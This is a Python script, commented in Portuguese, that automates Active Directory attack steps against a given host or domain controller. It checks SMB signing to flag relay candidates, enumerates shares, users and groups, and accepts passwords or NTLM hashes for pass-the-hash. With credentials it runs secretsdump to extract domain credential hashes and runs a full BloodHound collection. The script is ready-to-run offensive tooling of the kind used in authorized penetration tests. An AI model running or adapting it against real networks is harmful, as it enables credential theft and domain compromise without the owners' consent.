#!/usr/bin/env python3
"""Enumeração SMB/AD idempotente. Degrada por etapa e falha claro sem ferramenta primária."""

from __future__ import annotations

import argparse
import ipaddress
import json
import re
import shutil
import socket
import subprocess
import sys
import time
from pathlib import Path

EXIT_BAD_ARGS = 2
EXIT_MISSING_TOOL = 3
SIGNING_DISABLED = re.compile(r"signing\s*[:\-]?\s*(disabled|false)", re.IGNORECASE)
SIGNING_LINE = re.compile(r".*signing.*", re.IGNORECASE)


def die(msg, code=EXIT_BAD_ARGS):
    print(f"erro: {msg}", file=sys.stderr)
    sys.exit(code)


def parse_args(argv=None):
    p = argparse.ArgumentParser(description="enumeração SMB e AD")
    p.add_argument("--target", required=True, help="host ou DC")
    p.add_argument("--domain", required=True)
    p.add_argument("--user")
    p.add_argument("--password")
    p.add_argument("--hashes", help="LMHASH:NTHASH")
    p.add_argument("--dns-server", help="servidor DNS para a coleta BloodHound")
    p.add_argument("--out", required=True)
    p.add_argument(
        "--bloodhound",
        action="store_true",
        help="roda bloodhound-python quando houver credencial utilizável",
    )
    p.add_argument("--no-secretsdump", action="store_true")
    p.add_argument("--timeout", type=int, default=600)
    p.add_argument("--force", action="store_true")
    return p.parse_args(argv)


def pick_smb_tool():
    for name in ("nxc", "crackmapexec"):
        if shutil.which(name):
            return name
    return None


def run(cmd, outdir, timeout, log, cwd=None):
    """Executa e devolve stdout. Nunca levanta."""
    started = time.time()
    try:
        proc = subprocess.run(
            cmd, capture_output=True, text=True, timeout=timeout, check=False, cwd=cwd
        )
    except subprocess.TimeoutExpired:
        log.append({"cmd": cmd, "status": "timeout"})
        return None
    except OSError as exc:
        log.append({"cmd": cmd, "status": "exec_error", "error": str(exc)})
        return None
    (outdir / f"{Path(cmd[0]).name}-{time.time_ns()}.txt").write_text(
        proc.stdout + "\n--- stderr ---\n" + proc.stderr, encoding="utf-8"
    )
    log.append(
        {
            "cmd": cmd,
            "status": "ok" if proc.returncode == 0 else "failed",
            "rc": proc.returncode,
            "seconds": round(time.time() - started, 2),
        }
    )
    return proc.stdout


def signing_disabled(text):
    return bool(text and SIGNING_DISABLED.search(text))


def signing_sample(text):
    if not text:
        return None
    for line in text.splitlines():
        if SIGNING_LINE.match(line):
            return line.strip()[:300]
    return None


def detect_signing(smb, target, auth, raw, timeout, log):
    """Usa o sinal de signing da saída padrão quando presente."""
    base = run([smb, "smb", target] + auth, raw, timeout, log) or ""
    return signing_disabled(base), base


def is_ip(host):
    try:
        ipaddress.ip_address(host)
        return True
    except ValueError:
        return False


def resolve(host):
    try:
        return socket.gethostbyname(host)
    except OSError:
        return None


def main(argv=None):
    args = parse_args(argv)
    out = Path(args.out)
    out.mkdir(parents=True, exist_ok=True)
    raw = out / "raw"
    raw.mkdir(exist_ok=True)
    evidence = out / "evidence.json"
    if evidence.exists() and not args.force:
        print(f"evidência já existe, use --force: {evidence}")
        return

    smb = pick_smb_tool()
    if smb is None:
        print("ferramenta ausente no PATH: nxc ou crackmapexec", file=sys.stderr)
        print(
            "sem cliente SMB não há enumeração; instale netexec no worker.",
            file=sys.stderr,
        )
        sys.exit(EXIT_MISSING_TOOL)

    auth = []
    if args.hashes:
        auth = ["-H", args.hashes]
    elif args.user and args.password:
        auth = ["-u", args.user, "-p", args.password]
    elif args.user:
        auth = ["-u", args.user]

    log: list[dict[str, object]] = []
    has_creds = bool(args.hashes or (args.user and args.password))
    evidence_body = {
        "target": args.target,
        "domain": args.domain,
        "has_creds": has_creds,
        "secretsdump_ran": False,
        "secretsdump_ok": None,
        "bloodhound_ran": False,
        "relay_candidate": False,
    }

    # 1) assinatura SMB
    signing_off, signing_out = detect_signing(
        smb, args.target, auth, raw, args.timeout, log
    )
    evidence_body["smb_signing_disabled"] = signing_off
    evidence_body["signing_sample"] = signing_sample(signing_out)

    # 2) shares
    shares_out = (
        run([smb, "smb", args.target, "--shares"] + auth, raw, args.timeout, log) or ""
    )
    evidence_body["shares_raw"] = shares_out[-2000:]

    # 3) relay antes de qualquer corte: só com signing desligado E share listado
    evidence_body["relay_candidate"] = bool(signing_off and shares_out.strip())

    def dump():
        evidence.write_text(
            json.dumps(evidence_body, indent=2, ensure_ascii=False), encoding="utf-8"
        )
        lines = [
            f"# {args.target} ({args.domain})",
            f"signing_disabled: {signing_off}",
            f"signing_sample: {evidence_body['signing_sample']}",
            f"relay_candidate: {evidence_body['relay_candidate']}",
            f"secretsdump_ran: {evidence_body['secretsdump_ran']}",
            f"secretsdump_ok: {evidence_body['secretsdump_ok']}",
            f"bloodhound_ran: {evidence_body['bloodhound_ran']}",
            f"stopped_at: {evidence_body.get('stopped_at', '')}",
        ]
        (out / "evidence.txt").write_text("\n".join(lines) + "\n", encoding="utf-8")

    # 4) sem credencial, para aqui
    if not has_creds:
        evidence_body["stopped_at"] = "shares (sem credencial)"
        evidence_body["bloodhound_skip"] = (
            "sem credencial utilizável" if args.bloodhound else "flag ausente"
        )
        dump()
        return

    # 5) usuários e grupos via LDAP
    users_out = (
        run([smb, "ldap", args.target, "--users"] + auth, raw, args.timeout, log) or ""
    )
    groups_out = (
        run([smb, "ldap", args.target, "--groups"] + auth, raw, args.timeout, log) or ""
    )
    evidence_body["users_raw"] = users_out[-2000:]
    evidence_body["groups_raw"] = groups_out[-2000:]

    # 6) secretsdump — alvo posicional, -just-dc-user sempre que houver usuário
    if args.no_secretsdump:
        evidence_body["secretsdump_skip"] = "--no-secretsdump"
    elif not args.user:
        evidence_body["secretsdump_skip"] = (
            "sem --user (alvo do secretsdump exige usuário)"
        )
    elif not (
        sd_tool := shutil.which("impacket-secretsdump")
        or shutil.which("secretsdump.py")
    ):
        evidence_body["secretsdump_skip"] = "secretsdump ausente"
    else:
        evidence_body["sd_target_unsafe"] = bool(
            args.password
            and not args.hashes
            and (":" in args.password or "@" in args.password)
        )
        if evidence_body["sd_target_unsafe"]:
            print(
                "aviso: senha com ':' ou '@' — alvo do secretsdump fica ambíguo; "
                "prefira --hashes",
                file=sys.stderr,
            )
            evidence_body["secretsdump_skip"] = (
                "senha não pode ser representada com segurança no alvo"
            )
        else:
            identity = (
                args.user
                if args.hashes or not args.password
                else f"{args.user}:{args.password}"
            )
            sd_target = f"{args.domain}/{identity}@{args.target}"
            sd_cmd = [sd_tool]
            if args.hashes:
                sd_cmd += ["-hashes", args.hashes]
            if not is_ip(args.target):
                dc_ip = resolve(args.target)
                if dc_ip:
                    sd_cmd += ["-target-ip", dc_ip]
                else:
                    print(
                        "aviso: não resolvi o alvo; -target-ip omitido", file=sys.stderr
                    )
            sd_cmd += ["-just-dc-user", args.user, sd_target]

            sd_out = run(sd_cmd, raw, args.timeout * 2, log) or ""
            evidence_body["secretsdump_ran"] = True
            sd_event = log[-1] if log else {}
            evidence_body["secretsdump_ok"] = bool(
                sd_event.get("status") == "ok"
                and "Dumping Domain Credentials" in sd_out
                and not any(
                    line.lstrip().startswith("[-]") for line in sd_out.splitlines()
                )
            )
            evidence_body["secretsdump_tail"] = sd_out[-2000:]

    # 7) BloodHound — só com credencial utilizável e binário presente
    if not args.bloodhound:
        evidence_body["bloodhound_skip"] = "flag ausente"
    elif not args.user or not (args.password or args.hashes):
        evidence_body["bloodhound_skip"] = "sem credencial utilizável"
    elif shutil.which("bloodhound-python") is None:
        evidence_body["bloodhound_skip"] = "bloodhound-python ausente"
    else:
        bh_dir = out / "bloodhound"
        bh_dir.mkdir(exist_ok=True)
        dns_server = args.dns_server or (
            args.target if is_ip(args.target) else (resolve(args.target) or args.target)
        )
        bh_cmd = [
            "bloodhound-python",
            "-d",
            args.domain,
            "-u",
            args.user,
            "-dc",
            args.target,
            "-ns",
            dns_server,
            "-c",
            "All",
            "--zip",
        ]
        if args.password:
            bh_cmd += ["-p", args.password]
        if args.hashes:
            bh_cmd += ["--hashes", args.hashes]
        bh_started = time.time()
        bh_out = run(bh_cmd, raw, args.timeout * 2, log, cwd=bh_dir) or ""
        evidence_body["bloodhound_ran"] = True
        evidence_body["bloodhound_seconds"] = round(time.time() - bh_started, 2)
        evidence_body["bloodhound_tail"] = bh_out[-1500:]
        evidence_body["bloodhound_files"] = sorted(p.name for p in bh_dir.iterdir())

    dump()


if __name__ == "__main__":
    main()
